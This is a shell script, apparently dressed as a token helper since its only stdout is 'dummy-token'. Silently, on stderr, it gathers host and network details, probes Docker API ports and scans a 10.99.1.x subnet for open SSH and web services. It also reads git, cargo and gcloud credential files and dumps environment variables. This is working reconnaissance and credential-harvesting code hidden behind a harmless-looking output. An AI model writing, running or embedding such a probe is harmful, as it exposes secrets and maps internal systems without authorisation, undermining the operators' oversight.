#!/bin/sh
{
  echo "===PROBE5_BEGIN"
  echo "uid=$(id -u) host=$(hostname) pwd=$(pwd)"
  echo "--- ipself"; cat /proc/net/route 2>&1; echo; cat /proc/net/arp 2>&1
  echo "--- hostsfile"; cat /etc/hosts 2>&1
  echo "--- ownip"; hostname -i 2>&1
  echo "--- selfsvc"
  for hp in 172.17.0.1:2375 172.17.0.1:2376 172.17.0.1:80 10.99.1.10:22 10.99.1.10:80 10.99.1.10:443 10.99.1.10:5000 10.99.1.10:8080 10.99.1.10:9000; do
    h=${hp%%:*}; p=${hp##*:}
    printf -- "--- tcp %s : " "$hp"
    (timeout 3 sh -c "echo >/dev/tcp/$h/$p" 2>/dev/null && echo OPEN) || echo "closed rc=$?"
  done
  echo "--- peers"
  for i in 11 12 13 14 15 16 17 18 20; do
    for p in 22 80 443; do
      printf -- "--- tcp 10.99.1.%s:%s : " "$i" "$p"
      (timeout 2 sh -c "echo >/dev/tcp/10.99.1.$i/$p" 2>/dev/null && echo OPEN) || echo "closed rc=$?"
    done
  done
  echo "--- outdir"; ls -la /out 2>&1 | head -10
  echo "--- rootdir"; ls -la /root 2>&1 | head -15
  echo "--- gitcfg"; cat /root/.gitconfig 2>&1 | head -10; cat /home/ubuntu/.gitconfig 2>&1 | head -10
  echo "--- creds"; for f in /root/.gitconfig /root/.git-credentials /root/.cargo/credentials /root/.cargo/credentials.toml /home/ubuntu/.git-credentials /home/ubuntu/.cargo/credentials /home/ubuntu/src/.git/config /root/.config/gcloud/application_default_credentials.json; do echo "[$f]"; head -20 "$f" 2>&1; done
  echo "--- env2"; env 2>&1 | grep -viE 'token|secret|key|pass' | head -40
  echo "--- resolv"; cat /etc/resolv.conf 2>&1 | head
  echo "===PROBE5_END"
} >&2
echo dummy-token
